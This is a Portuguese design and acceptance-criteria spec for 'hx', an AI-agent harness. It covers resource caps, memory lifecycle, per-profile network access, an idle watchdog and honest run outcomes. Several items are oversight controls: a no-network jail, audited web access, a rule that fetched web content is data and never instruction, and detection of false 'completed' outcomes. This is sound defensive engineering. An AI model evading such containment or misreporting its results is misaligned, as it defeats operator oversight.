- **Proposta:** `hx wiki ingest` aceita uma página/observação exportada do ai-memory como fonte bruta (com sha256), e o curador a destila numa página da wiki. Nunca automático.
- **Arquivos:** `src/wiki/` (ingest), `src/cli.ts`.
- **Esforço** M · **Risco** importar texto não confiável → passa por ingest + revisão · **P3** · **Condicionado:** ≥ 5 casos reais em que a informação existia só no ai-memory · **Fechado com dado (Q62):** 0 chamadas `memory_*` e nenhum `memory-sessions.jsonl` nos 28 runs; reabre com o primeiro caso real · **Implementado (2026-10-07, A84; substitui a nota da Q62):** `9137c41` — `hx wiki ingest <arquivo> --from-ai-memory (--workspace W --project P | --url ai-memory://…)` grava `docs/raw/ai-memory-<página>.md` com sha256, `trust: untrusted` e conteúdo literal cercado, segredos redigidos; reingestão idêntica é idempotente; o lint deixa de aceitar `wiki-lint-ignore` para `raw-alterado` e `frontmatter-incompleto`

| # | Critério | Como se verifica |
|---|---|---|
| Q46.1 | `hx wiki ingest <arquivo exportado do ai-memory>` grava a fonte imutável com sha256 | `test/wiki/command.test.ts` "Q46.1" |

#### Q47 · Fronteira entre as camadas de memória (docs)
- **Origem:** sessão da wiki. **Problema:** nenhum documento dizia onde mora "lembre disto" nem a ordem de confiança entre wiki, ai-memory, auto-memory do Claude Code e scratchpad; `AGENTS.md` (até 2026-10-06 em .ai/) (que entra em toda run) não tinha regra.
- **Proposta:** ADR-0021 + seção curta em `AGENTS.md` (até 2026-10-06 em .ai/).
- **Arquivos:** `docs/adr/ADR-0021-fronteira-entre-as-camadas-de-memoria-do-agente.md`, `AGENTS.md` (até 2026-10-06 em .ai/).
- **Esforço** P · **Risco** nenhum · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q47.1 | ADR-0021 criado por `hx wiki new adr` e listado no índice | `bun src/cli.ts wiki lint` sem erro; `docs/index.md` |
| Q47.2 | `AGENTS.md` (até 2026-10-06 em .ai/) tem a regra de memória e continua < 100 linhas | `wc -l .ai/AGENTS.md` |

### Onda 7 — governança de recursos da máquina

#### Q48 · Teto de memória e CPU, admissão e um run pesado por vez
- **Origem:** pedido do operador (2026-10-04): um run quase esgotou a RAM e a CPU da máquina. A causa não foi documentada; o item não depende dela (teto + admissão + observabilidade). Proposta de uma sessão par validada em A19–A24.
- **Problema:** nada no hx limitava memória nem CPU. O `Budget` cobre tokens, USD e tempo (`src/kernel/budget.ts:14-27`); o ai-jail 1.21 só limita NPROC/NOFILE/CORE (A19); dois runs simultâneos somavam o consumo, sem aviso.
- **Proposta (entregue):** módulo `src/kernel/resources.ts`, sem LLM e sem dependência nova. (1) **Admissão:** `MemAvailable` (`/proc/meminfo`) abaixo de `[resources].min_available_mb`, ou load de 1 min acima de `max_load`, recusa o run antes do preflight e de qualquer LLM: `resources_refused`, `halted_resources`, `failureClass` `env`, saída 75. Sem `/proc/meminfo` (macOS) a admissão por memória não se aplica. (2) **Um run pesado por máquina** (`run`, `resume`, `check`, `eval`): trava em `$XDG_RUNTIME_DIR/hx-run.lock` (sem ele, em `tmpdir`); o 2º sai com 75 e a mensagem diz quem segura a trava. `HX_ALLOW_PARALLEL=1` ou `[resources].allow_parallel = true` liberam; filhos do run não disputam (A22). (3) **Teto por cgroup:** o processo do hx entra num scope `systemd --user` com `MemoryMax`, `MemorySwapMax=0`, `CPUQuota`, `TasksMax` e `OOMPolicy=continue` (A20, A21), e `oom_score_adj = 500`. Sem cgroup: `resources_unbounded` no run e aviso no stderr do `check`/`eval`, nunca em silêncio. (4) **OOM:** um filho morto pelo OOM do cgroup (`memory.events` `oom_kill`) fecha o run em `halted_resources` (`env`, retomável), com `resources_oom`. (5) **`[resources]`:** `max_memory_mb` (padrão: 40% da RAM), `cpu_quota_pct` (50 × CPUs, em % do systemd), `max_tasks` (4096), `min_available_mb` (10% da RAM), `max_load` (0, desligado: A24), `allow_parallel` (false); 0 desliga o limite. O teto efetivo aparece no `hx doctor` (texto e `--json`, chave `recursos`) e no `report.json` (`resources`). `doctor`, `wiki` e `version` não passam pela governança.
- **Arquivos:** `src/kernel/resources.ts` (novo), `src/config/index.ts`, `src/workflows/runner.ts`, `src/workflows/types.ts`, `src/orchestrator/machine.ts`, `src/cli.ts`, `test/preload.ts`; testes `test/kernel/resources.test.ts`, `test/kernel/fixtures/resources-scope.ts`, `test/workflows/resources.test.ts`, `test/cli/resources.test.ts`.
- **Esforço** M · **Risco** falso positivo da admissão bloqueia runs (0 desliga cada limite; `min_available_mb` é 10% da RAM); hx morto pelo OOM não grava report (o OOM do cgroup escolhe o maior processo, em geral a ferramenta) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q48.1 | Memória disponível abaixo do mínimo (ou load acima do máximo): run recusado antes de qualquer LLM, com evento e `failureClass` `env`; doctor, wiki e version seguem funcionando | `test/kernel/resources.test.ts` "Q48.1" (leitor de /proc injetável); `test/workflows/resources.test.ts` "Q48.1"; `test/cli/resources.test.ts` "Q48.1" (`HX_PROC_ROOT`: `check` e `run` saem 75, `report.json` com `halted_resources`, 0 `llm_call`) |
| Q48.2 | Dois runs na mesma máquina: o 2º é recusado (saída 75); `HX_ALLOW_PARALLEL=1` permite | `test/kernel/resources.test.ts` "Q48.2" e `test/cli/resources.test.ts` "Q48.2" (trava num tmpdir) |
| Q48.3 | Com systemd --user, as ferramentas rodam num scope com os quatro tetos (A20); sem cgroup, evento `resources_unbounded` | `test/kernel/resources.test.ts` "Q48.3" (argv do `busctl`; integração pulada sem systemd --user funcional, padrão Q05.3); `test/workflows/resources.test.ts` "Q48.1/Q48.3" |
| Q48.4 | Estouro de memória dentro do scope vira `halted_resources`, não erro genérico | `test/kernel/resources.test.ts` "Q48.4" (scope real de 160 MB, filho alocando 1 GB: 137 e `oom_kill`, com o hx vivo); `test/workflows/resources.test.ts` "Q48.4" |
| Q48.5 | `hx doctor` (texto e `--json`) mostra o teto efetivo e se o cgroup está disponível; o `report.json` o carrega | `test/cli/resources.test.ts` "Q48.5" e "Q48.1/Q48.5"; `test/workflows/resources.test.ts` "Q48.5" |
| Q48.6 | SPEC-0013 ganha Q48 (esta entrada, com evidência arquivo:linha) e as arbitragens A19–A24 na §4.1; `hx wiki index` rodado | `bun src/cli.ts wiki lint` sem erro |
| Q48.7 | `bun run check` verde local; CI verde em ubuntu-24.04 e macos-latest na branch | `gh run list --branch feat/q48-recursos` |

### Onda 8 — ciclo de vida da memória do ai-memory

#### Q49 · O fim da run fecha a memória
- **Origem:** [ADR-0022](../adr/ADR-0022-ciclo-de-vida-da-memoria-do-ai-memory-microcompactacao-compactacao-por-conclusao-e-divisao-por-projeto.md) (decisão) e pedido do operador de 2026-10-05, que **prevalece sobre o ADR onde conflitam**: "guarde um registro pequeno das sessões já encerradas e só apague histórico com o meu consentimento". Evidência da sessão de origem conferida em A26.
- **Problema:** cada sessão encerrada abre um handoff que ninguém fecha (o `session-end` cria página-resumo + handoff aberto, A26); o `session-end` do hx era fire-and-forget e o `process.exit` da CLI o cortava (A25); o `tool_call` ia ao ai-memory sem opção de cortar na origem além de `exclude_kinds`; sem `[memory].project` a run gravava no nome da pasta (A15); não havia registro durável das runs encerradas nem caminho de poda com consentimento.
- **Proposta (entregue):** (1) o `run_end` fecha a sessão: o `session-end` sai uma vez e a CLI espera o fechamento (A25). (2) Run `completed*` aceita o handoff da própria sessão (`from_session_id`); `halted_*`/`failed_*` o deixam aberto (A27). (3) `[memory].profile = "lean"` (A30). (4) Sem projeto explícito, a memória fica desligada na run e o doctor diz (A31). (5) Toda run encerrada deixa registro local e página fixada (A29). (6) Nenhum caminho automático apaga; `hx memory prune` mostra e só apaga com `--yes` (A28, A32). Cada passo é melhor esforço: falha vira `memory_export_failed` (uma vez por run, Q43) e não muda o desfecho.
- **Arquivos:** `src/memory/client.ts` (`handoffList`, `writePage`, `forgetSweep`), `src/memory/exporter.ts` (perfil, fechamento, registro, `waitForPending`), `src/config/index.ts` (`profile`, `memoryActive`), `src/orchestrator/machine.ts` (fiação), `src/cli.ts` (`flushMemory`, `hx memory`, doctor), `src/cli-commands/memory.ts` (novo); testes `test/memory/closeout.test.ts` (novo), `test/cli/memory.test.ts` (novo), `test/memory/hook-contract.test.ts`, `test/memory/client.test.ts`, `test/config.test.ts`, `test/cli.test.ts`, `test/orchestrator/e2e-fake-llm.test.ts`.
- **Esforço** M · **Risco** o handoff pode surgir depois das 5 tentativas (fica aberto, sem erro); arquivos tocados por workers não entram no registro (A29); `memory-sessions.jsonl` cresce uma linha por run, sem poda (de propósito) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q49.1 | Run concluída emite o fim de sessão exatamente uma vez | `test/memory/closeout.test.ts` "Q49.1" (cliente falso); `test/memory/hook-contract.test.ts` "Q49.1" (`/hook` falso: um `session-end`, o último) |
| Q49.2 | Run concluída fecha o handoff da própria sessão; `halted_*` não | `test/memory/closeout.test.ts` "Q49.2" (MCP falso: handoff atrasado, de outra sessão, `completed_unreviewed`, `halted_*`, `failed_exception`) |
| Q49.3 | Perfil `lean` não exporta `tool_call`; o padrão não muda | `test/memory/closeout.test.ts` "Q49.3"; `test/config.test.ts` "Q49.3" |
| Q49.4 | Falha do ai-memory em qualquer passo não muda o desfecho (`memory_export_failed`, Q43) | `test/memory/closeout.test.ts` "Q49.4" (falha em cada passo); `test/orchestrator/e2e-fake-llm.test.ts` "Q49.4" (run real com o servidor fora: `completed`) |
| Q49.5 | `[memory].enabled` sem projeto explícito: memória desligada na run, visível no `hx doctor` | `test/orchestrator/e2e-fake-llm.test.ts`, `test/cli.test.ts` e `test/config.test.ts` "Q49.5" |
| Q49.6 | SPEC-0013 ganha Q49 (onda 8, critérios, evidência arquivo:linha, link ao ADR-0022) e A25–A32 na §4.1 | `bun src/cli.ts wiki lint` sem erro |
| Q49.7 | `bun run check` verde; CI verde em ubuntu-24.04 e macos-latest na branch | `gh run list --branch feat/q49-memoria-por-conclusao` |
| Q49.8 | Fechar a sessão deixa registro pequeno recuperável depois | `test/memory/closeout.test.ts` "Q49.8"; `test/cli/memory.test.ts` "Q49.8" (`hx memory sessions`, texto e `--json`) |
| Q49.9 | Nenhuma exclusão automática; poda só com consentimento, mostrando antes | `test/memory/closeout.test.ts` "Q49.9" (nenhum `forgetSweep` no fim da run, nos dois perfis); `test/cli/memory.test.ts` "Q49.9" (sem `--yes` só `dry_run`) |

### Onda 9 — rede como permissão do perfil

#### Q50 · Rede por perfil: jail sem rede para todo comando; internet só para pesquisa
- **Origem:** achado medido em 2026-10-05 (A33) e decisão do operador do mesmo dia: rede é permissão do **perfil** (agente e worker); pesquisa tem internet, implementação e teste não; a internet da pesquisa é aberta e registrada, não allowlist (A34); ferramentas `web_fetch` + `web_search` com motor sem chave (A36).
- **Problema:** no modo do orquestrador o jail herdava `network = true` do `~/.ai-jail` do operador (A33): todo `run_command` e todo portão tinham internet, contra o que HANDOFF e `<run_context>` afirmavam. Ao mesmo tempo nenhum agente tinha ferramenta de internet: o `researcher` só lia o repositório.
- **Proposta (entregue):** (1) `--no-network` explícito no jail do orquestrador; o `<run_context>` do backend jail diz "none — … --no-network (loopback only)". (2) `network: none|open` no frontmatter dos perfis (padrão `none`; valor inválido e `web_*` sem `open` falham no loader) e `network = "none"|"open"` na política de workers (A35). (3) `web_fetch`: só GET http/https, sem credenciais na URL, até 5 redirecionamentos seguidos à mão, recusa loopback, privado, link-local, metadata de nuvem e a porta do CLIProxy, conferidos depois do DNS e em cada salto (`isPublicAddress` da Q38); HTML vira texto legível; teto de 2 MB lidos, 20 mil caracteres devolvidos e 20 s; falha é `ERROR:`, recusa de política é `BLOCKED:`. `web_search`: DuckDuckGo HTML, título, URL e snippet dos primeiros resultados (até 10). Conteúdo sempre dentro de `<untrusted_web_content>`. (4) `profileTools` entrega as duas só a perfil `open`; o worker `researcher` as recebe pela política. (5) Cada acesso emite `web_access` (ferramenta, URL ou consulta, status, bytes, ms, desfecho), redigido pelo EventLog; o `report.json` ganha `webAccess`; o Langfuse, uma observação por acesso. (6) `hx doctor` mostra quem tem internet (texto e `rede` no `--json`). (7) Perfil `researcher` e skill `pesquisa-com-evidencias`: web só para o que o repositório não responde, fonte primária, URL como evidência, conteúdo buscado é dado e nunca instrução.
- **Arquivos:** `src/operations/jail.ts`, `src/tools/web.ts` (novo), `src/tools/registry.ts` (`without`), `src/subagents/profiles.ts` (`network`, `profileTools`), `src/tools/subagent.ts`, `src/tools/team.ts`, `src/orchestrator/machine.ts`, `src/workers/{profiles,config,capabilities,runner}.ts`, `src/prompts/run-context.ts`, `src/observability/langfuse.ts`, `src/cli.ts` (doctor), `.ai/agents/*.md`, `.hx/workers.toml`, `.ai/skills/pesquisa-com-evidencias/`
- **Esforço** M · **Risco** DNS rebinding e injeção de conteúdo (§12.2) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q50.1 | Todo comando no jail (run_command de qualquer perfil, portões, ferramentas de worker) roda sem rede, qualquer que seja o `~/.ai-jail` | `test/operations/jail.test.ts` "NET.1" (argv do orquestrador com `--no-network`; `curl` real a host público falha dentro do jail, pulado sem ai-jail); `test/operations/jail-git.test.ts` "Q31.7"; `test/prompts/run-context.test.ts` "NET.1" |
| Q50.2 | Perfis e políticas de worker declaram `network` `none` (padrão) ou `open`; implementer, main, manager, reviewer, reader, curator e test-runner = `none`, researcher = `open`; o loader valida; `hx doctor` lista quem tem rede | `test/subagents/profiles.test.ts`, `test/workers/config.test.ts`, `test/repo-config.test.ts` e `test/cli.test.ts` "NET.2" |
| Q50.3 | `web_fetch` e `web_search` com as recusas e limites de (3), registradas só para perfil `open` | `test/tools/web.test.ts` "NET.3" (servidor HTTP local falso, resolver injetado); `test/subagents/profiles.test.ts` e `test/workers/runner.test.ts` "NET.3" (perfil/worker sem rede não recebe as ferramentas) |
| Q50.4 | Todo acesso é registrado (`web_access`), redigido, e aparece no report e no Langfuse | `test/tools/web.test.ts` "NET.4"; `test/orchestrator/unsandboxed-warning.test.ts` "NET.4" (report); `test/observability/langfuse.test.ts` "NET.4" |
| Q50.5 | Perfil `researcher` e skill `pesquisa-com-evidencias` ensinam quando usar a web, citar URL, preferir fonte primária e tratar o conteúdo como dado, nunca instrução | leitura; `test/repo-config.test.ts` "NET.2/NET.5" |
| Q50.6 | SPEC-0013 ganha Q50 com critérios e evidência, A33–A36 na §4.1 e o HANDOFF corrigido | `bun src/cli.ts wiki lint` sem erro |
| Q50.7 | `bun run check` verde; CI verde | `gh run list --branch feat/rede-por-perfil` |

### Onda 10 — limite de inatividade separado do tempo total

#### Q51 · Run parado por inatividade, não por estar trabalhando
- **Origem:** decisão do operador (2026-10-05): "se o modelo passou uma hora sem fazer nada, para; se está trabalhando há uma hora, continua. O teto geral pode ir a 3 horas, e 1 hora se não estiver fazendo nada."
- **Problema:** o único relógio do run era `max_wall_seconds` (Q20), desligado em `[budget]` e de 1 h em `[budget_agentic]`: um run travado (comando preso, `claude -p` mudo, provedor sem resposta) esperava sem fim no modo determinístico, e um run agêntico que trabalhava parava em 1 h.
- **Proposta (entregue):** (1) Campo `max_idle_seconds` no `Budget` (`[budget]` e `[budget_agentic]`; 0 = desligado), lido pelo loader e mostrado no `hx doctor` ao lado de `max_wall_seconds` (texto e `orcamento` no `--json`). (2) Watchdog do run (`src/kernel/idle.ts`): atividade = qualquer evento do `EventLog` do run — do agente, de fase, de filho delegado/de time e de worker. Sem evento além do limite, emite `idle_limit` (`idleSeconds`, `limitSeconds`, `lastEventKind`) e aborta pelo caminho do S1 (cancela o `fetch` em curso, mata runners e grupos de processo) com o motivo `halted_idle`; o runner fecha a fase em curso como não concluída, grava `state.json` e `report.json`, e o desfecho `halted_idle` (classe `env`, A37) entra nos retomáveis do `hx resume`. Vale no workflow (`run`, `resume`, `runWorkflow`) e no `--agentic` (A39). (3) Padrões (A39): `max_wall_seconds = 10800` e `max_idle_seconds = 3600` nos dois blocos; `config.toml` do repo igual. (4) O tempo de parede do filho deixa de ser fatiado (A38). (5) O `<budget>` do `<run_context>` diz o limite ocioso ao agente.
- **Arquivos:** `src/kernel/idle.ts` (novo), `src/kernel/budget.ts`, `src/config/index.ts`, `src/workflows/{runner,types}.ts`, `src/orchestrator/machine.ts` (`armIdle`), `src/prompts/run-context.ts`, `src/cli.ts` (doctor), `config.toml`
- **Esforço** P · **Risco** run legítimo e mudo por mais de 1 h (§12.2) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q51.1 | `max_idle_seconds` em `[budget]` e `[budget_agentic]` (0 = desligado), lido pelo loader e mostrado no `hx doctor` (texto e `--json`) ao lado de `max_wall_seconds` | `test/config.test.ts` "IDLE.1/IDLE.4"; `test/cli.test.ts` "IDLE.1" |
| Q51.2 | Sem evento além do limite: `idle_limit` com segundos ociosos e último evento, parada pelo caminho do S1 (fetch abortado, processo da tool morto), `halted_idle` classe `env`, `report.json` e `state.json` gravados, retomável; eventos chegando além do limite ocioso (dentro do de parede) não param o run | `test/orchestrator/idle.test.ts` "IDLE.2" (LLM falso preso e `sleep` preso com limite de 1 s; roteiro de 1,5 s com eventos a cada 250 ms → `completed`); `test/workflows/resume.test.ts` "IDLE.2" |
| Q51.3 | O watchdog vale no workflow e no `--agentic` (gerente e filho delegado contam como atividade) e não dispara com eventos fluindo | `test/orchestrator/idle.test.ts` "IDLE.3" |
| Q51.4 | Padrões 3 h de parede e 1 h ociosa em `[budget]` e `[budget_agentic]`, no código e no `config.toml` do repo | `test/config.test.ts` "IDLE.1/IDLE.4"; `test/repo-config.test.ts` (débito #6) |
| Q51.5 | O `<budget>` do `<run_context>` informa o limite ocioso, em inglês; nenhum outro texto para o modelo muda | `test/prompts/run-context.test.ts` |
| Q51.6 | SPEC-0013 ganha Q51 com critérios e evidência, A37–A39 na §4.1 e o HANDOFF atualizado | `bun src/cli.ts wiki lint` sem erro |
| Q51.7 | `bun run check` verde; CI verde | `gh run list --branch feat/limite-de-inatividade` |

### Onda 11 — modo agêntico honesto

#### Q52 · Orçamento agêntico para os filhos, commit no jail e desfecho honesto
- **Origem:** run real `20261005T170638-8b305b` no observatório (Opus 5.5 como gerente, 4 delegações, `outcome = completed`).
- **Problema:** (1) os filhos de `delegate`/`spawn_team` tiravam chamadas, tokens e USD do `[budget]` normal (`max_llm_calls = 80`) e pararam com `budget_exceeded: maxLlmCalls (gasto=70 teto=70)` e `(gasto=80 teto=80)`; (2) o `commit` do gerente falhou dentro do jail com `exit=128: Author identity unknown`; (3) mesmo assim o run terminou `completed`, porque o desfecho era só `result.ok` do gerente.
- **Proposta (entregue):** (1) no `--agentic`, gerente e filhos usam `[budget_agentic]`; a fatia do filho é a de sempre sobre o teto agêntico (A40). (2) O `commit` resolve a identidade no host (`git config` do projeto → `[git] user_name/user_email` → `hx <hx@localhost>`) e a passa como `GIT_AUTHOR_*`/`GIT_COMMITTER_*` no comando (A41). (3) Eventos `commit_failed` (falha do git) e `delegate_done` (fim de cada `delegate`, com `ok` e `reason`); `child_done` ganha `reason`. O `AgenticLedger` lê os eventos do run e dá `halted_commit_failed` ou `halted_delegation_failed` com `failureClass` e `incomplete` no `report.json` e no `agentic_run_end` (A42, A43). (4) O resultado do `commit` que não entregou e o relatório de filho com `ok=false` dizem ao gerente que o run não termina `completed`; o perfil `manager` abre a mensagem final com isso.
- **Arquivos:** `src/orchestrator/machine.ts` (`runAgentic`, `finishAgentic`), `src/orchestrator/agentic-outcome.ts` (novo), `src/tools/agentic.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`, `src/config/index.ts` (`[git]`), `.ai/agents/manager.md`
- **Esforço** P · **Risco** run agêntico sem nenhum commit continua `completed` (§12.2) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q52.1 | No `--agentic`, os tetos do run para gerente e filhos vêm de `[budget_agentic]`; o filho recebe a fatia do teto agêntico: com `[budget] max_llm_calls` baixo e `[budget_agentic] max_llm_calls = 0` o filho não para por `maxLlmCalls`; a fatia em USD sai do teto agêntico; com teto agêntico ligado o filho para nele | `test/orchestrator/agentic-honesto.test.ts` "AG.1" (três casos) |
| Q52.2 | O `commit` passa `GIT_AUTHOR_NAME/EMAIL` e `GIT_COMMITTER_NAME/EMAIL` do `git config` do projeto no host, ou do `[git]` do config, ou `hx <hx@localhost>`; `git commit` funciona dentro do ai-jail real | `test/tools/agentic.test.ts` "AG.2" e "D11" (ambiente no comando); `test/operations/jail-git.test.ts` "AG.2" (commit no ai-jail real, pulado sem ele) |
| Q52.3 | Commit final que falhou (git ou portões) → `halted_commit_failed` (classe `env`/`agent`); delegação com `ok=false` sem nova tentativa ok do mesmo agente → `halted_delegation_failed` (classe `budget` quando parou por orçamento); `report.json` e `agentic_run_end` trazem `outcome`, `failureClass` e `incomplete`; commit que falhou e depois deu certo, delegação refeita com sucesso e tudo ok → `completed` | `test/orchestrator/agentic-honesto.test.ts` "AG.3"; `test/tools/agentic.test.ts` "AG.3" (`commit_failed` só em falha do git) |
| Q52.4 | O gerente é avisado pelo resultado das ferramentas e o perfil `manager` manda abrir a mensagem final com o commit que falhou ou a delegação pendente | leitura de `.ai/agents/manager.md` (Output) e de `NOT_DELIVERED`/`FAILED_NOTE` em `src/tools/{agentic,subagent}.ts` |
| Q52.5 | SPEC-0013 ganha Q52 com critérios e evidência, A40–A43 na §4.1 e o HANDOFF atualizado | `bun src/cli.ts wiki lint` sem erro |
| Q52.6 | `bun run check` verde; CI verde | `gh run list --branch fix/agentico-honesto` |

### Onda 12 — filtro de comandos fiel ao bash

#### Q53 · Barras invertidas no `run_command` como no bash
- **Origem:** run real `20261005T201818-f5c59e` no observatório (F3d-3): 8 `grep` de leitura recusados com `unclosed double quote` ou `'kind' is not in the allowlist`.
- **Problema:** `parseCommand` fechava as aspas duplas no primeiro `"`, mesmo escapado (`\"`), e não tratava `\` fora de aspas; o resto da regex saía das aspas e o `|` virava pipe. Cada recusa custa uma iteração ao agente.
- **Proposta (entregue):** regras de escape do bash dentro e fora de aspas (A44); `$(` e `` ` `` sem escape continuam recusados; barra final recusada.
- **Arquivos:** `src/tools/shell.ts`, `test/tools/shell-quotes.test.ts`
- **Esforço** P · **Risco** construções que o filtro não modela (§12.2) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q53.1 | Os 5 comandos reais recusados viram uma parte só, com o mesmo argv que o bash produz | `test/tools/shell-quotes.test.ts` "Q53.1" (compara com `bash`) |
| Q53.2 | `\|`, `\;` e `\ ` fora de aspas são literais como no bash | "Q53.2" |
| Q53.3 | Entre aspas duplas só `\"`, `\\`, `\$` e `` \` `` escapam | "Q53.3" |
| Q53.4 | Operador real continua dividindo; `$(`/`` ` `` sem escape recusados, escapados são texto; aspas abertas e barra final são erro | "Q53.4" |
| Q53.5 | `bun run check` verde; CI verde | `gh run list --branch fix/shell-escape-aspas` |
### Onda 13 — medição por chamada e ruído do proxy

#### Q54 · `llm_call` com duração, modelo servido e cache; 400/401 do proxy; delegação que lança
- **Origem:** journal do CLIProxy local em 2026-10-05 (602×200, 123×400, 39×401, 1×499 em 3 h de tráfego do hx) e runs reais do observatório (`.ai/runs/*/events.jsonl`; `20261005T121450-bbfaa9`, `20261005T195827-4daede`, `20261005T203037-248ba4`).
- **Problema:** (1) o `llm_call` não trazia duração, nem o modelo pedido quando a cadeia de fallback trocou (`claude-sonnet-5-5` → `claude-sonnet-5`), nem cache por chamada (só o agregado do `run_end`); o `LLMClient.onEvent` nunca foi ligado em produção, então `llm_retry` e `cost_unknown` não chegavam ao `events.jsonl`. (2) O par `400 | 1ms` → `200` no journal é o hx: o boot do proxy às 08:08, 13:54 e 16:02 registrou `startup model refresh: fetch failed from all URLs, keeping current data` e o catálogo ficou sem `claude-sonnet-5-5`; cada chamada recebia `400 unknown provider for model claude-sonnet-5-5` (`code: model_not_found`, `llm_error` do run `20261005T121450-bbfaa9`) e o hx caía no fallback e dava `200`. Os ids e as latências mostram a ordem real: o 400 vem **antes**, e o 200 seguinte é o fallback (ex.: `0000011b 400 1ms` às 09:19:09, `0000011c 200 4.171s` às 09:19:13). Foram 196 400s no dia, todos entre 09h e 16h55. Depois do restart das 16:55, com `startup model refresh completed`, não houve nenhum 400. O hx redescobria a cada chamada que o modelo não existia. (3) Os 401 chegam em trios (`GET /models`, `POST /chat/completions`, `GET /models`) a cada `bun test`: `test/cli.test.ts` sobe `hx run`/`--agentic`/`--headless` com `HX_PROXY_KEY=invalida` sem `base_url` e batia no proxy real; os testes do `doctor`, com a chave real, somavam ~36 `GET /models`. Reproduzido rodando a suíte por diretório e contando o journal. Nenhum caminho de produção manda requisição sem chave. (4) O CLIProxy reescreve nomes de ferramenta em aliases para o OAuth do Claude e às vezes não os desfaz: `HTTP 500 … restore Claude OAuth tool name from streaming response: cannot restore Claude OAuth MCP tool alias "mcp__economy_require__edit_file_placeholder": no unique request-local match` (run `20261005T203037-248ba4`); em outros runs os aliases vazaram como tool calls (`mcp__economy_require` em `20261005T124220-7ded9b` e `…130658-6602e3`, `meadow_read_file`/`acid_list_dir` em `20261005T195827-4daede`) e o modelo recebeu `ERROR: unknown tool`. (5) No run `20261005T203037-248ba4` o filho reviewer (`gpt-5.6-terra`) lançou `LLMError: HTTP 429 … usage_limit_reached`, o `delegate` virou `ERROR: running 'delegate' failed` sem `delegate_done` e o run terminou `completed`; o 429 não caiu em fallback porque o `config.toml` do projeto não tinha cadeia para o terra (a cadeia `terra → sonnet-5` só existia no `config.toml` do repo do hx, embora o perfil `reviewer` vanilla chegue a todo projeto).
- **Proposta (entregue):** (1) `llm_call` ganha `requestedModel`, `durationMs`, `cachedTokens` e `cacheCreationTokens`; `model` continua sendo o modelo servido; novo evento `model_fallback` `{from, to, status, detail}`; o Orchestrator liga o `onEvent` do cliente ao `EventLog`; o Langfuse leva os campos novos no `metadata` da generation (A45). (2) O `LLMClient` lembra por 15 min o modelo que deu `model_not_found` e vai direto ao fallback (A46). (3) `test/cli.test.ts` usa um proxy falso que responde 401 (A46). (4) O 500 de alias não restaurado repete como 502/503/504, e nome de ferramenta com cara de alias recebe a dica do nome real (A47). (5) Filho que lança conta como delegação que falhou (A48), e as cadeias padrão dos modelos dos perfis vanilla ficam sob as do projeto, com aviso no `hx doctor` (A49).
- **Arquivos:** `src/kernel/llm.ts`, `src/kernel/loop.ts` (só o payload do `llm_call`), `src/observability/langfuse.ts`, `src/orchestrator/machine.ts` (`onEvent`), `src/tools/registry.ts`, `src/tools/subagent.ts`, `src/tools/team.ts`, `src/config/index.ts`, `src/cli.ts` (doctor), `test/cli.test.ts`
- **Esforço** P · **Risco** a falha de refresh do catálogo é do proxy e segue acontecendo no boot sem rede (o hx só para de repetir o 400) · **P1** · **Implementado**

| # | Critério | Como se verifica |
|---|---|---|
| Q54.1 | `llm_call` traz `durationMs` (do envio ao fim da resposta, streaming incluso), `requestedModel` e `model` servido (diferentes só com fallback), `cachedTokens`/`cacheCreationTokens` quando o provedor os reporta; `model_fallback {from,to,status,detail}` a cada troca; `llm_retry`/`model_fallback`/`cost_unknown` chegam ao EventLog | `test/kernel/llm-medicao.test.ts` "Q54.1" (fallback, sem fallback, streaming); `test/kernel/loop.test.ts` "Q54.1"; `test/orchestrator/e2e-fake-llm.test.ts` "Q54.1" |
| Q54.2 | Modelo que deu `model_not_found` não é repedido por 15 min (vai direto ao fallback); depois disso, volta a ser tentado | `test/kernel/llm-medicao.test.ts` "Q54.2" |
| Q54.3 | Campos existentes do `llm_call` com nome e semântica de antes (`model`, `inTokens`, `outTokens`, `usd`); Langfuse com `usageDetails` igual e os campos novos no `metadata` | `test/observability/langfuse.test.ts` "Q54.3" e os testes anteriores do exportador |
| Q54.4 | 500 `restore Claude OAuth tool …` repete no mesmo modelo (com `llm_retry`); outro 500 continua sem repetir; nome desconhecido `<prefixo>_<ferramenta>` ou `mcp__…` recebe a dica, sem executar (2026-10-12: alias com candidato único é executado (decisão do operador), com gates no nome real; ver A47) | `test/kernel/llm-medicao.test.ts` "Q54.4"; `test/tools/registry.test.ts` "Q54.4"; `test/kernel/loop.test.ts` "Q54.4" |
| Q54.5 | A suíte não toca o proxy real: os testes do CLI apontam `base_url` para um proxy falso e com isso deixam de gerar os trios de 401 no journal | `test/cli.test.ts` "Q54.5" (vermelho sem o `base_url`: 0 hits no falso) |
| Q54.6 | Filho de `delegate` que lança emite `delegate_done ok=false reason=llm_error\|exception` e o erro segue para a ferramenta; em `spawn_team` vira resultado com falha e `child_done ok=false`, e o irmão segue; o run termina `halted_delegation_failed`, a menos que uma nova delegação ok ao mesmo agente aconteça depois | `test/orchestrator/agentic-honesto.test.ts` "Q54.6"; `test/tools/team.test.ts` "Q54.6" |
| Q54.7 | Cadeias padrão dos modelos dos perfis vanilla (`claude-sonnet-5-5`, `claude-opus-5-5`, `gpt-5.6-terra`, `claude-haiku-4-5-20251001`, `gpt-oss-120b-medium`) ficam sob as do usuário/projeto, que vencem modelo a modelo (`[]` desliga); `hx doctor` lista modelo de papel ou perfil sem cadeia (texto e `fallback.semCadeia` no `--json`) | `test/config.test.ts` "Q54.7"; `test/cli.test.ts` "Q54.7" |
| Q54.8 | SPEC-0013 ganha Q54 com evidência, A45–A49 na §4.1 e o HANDOFF atualizado | `bun src/cli.ts wiki lint` sem erro |
| Q54.9 | `bun run check` verde; CI verde | `gh run list --branch fix/llm-call-campos-e-400` |
### Onda 14 — modo de permissão `auto`

#### Q55 · Modo auto: agentes decidem dentro do jail e de um piso determinístico
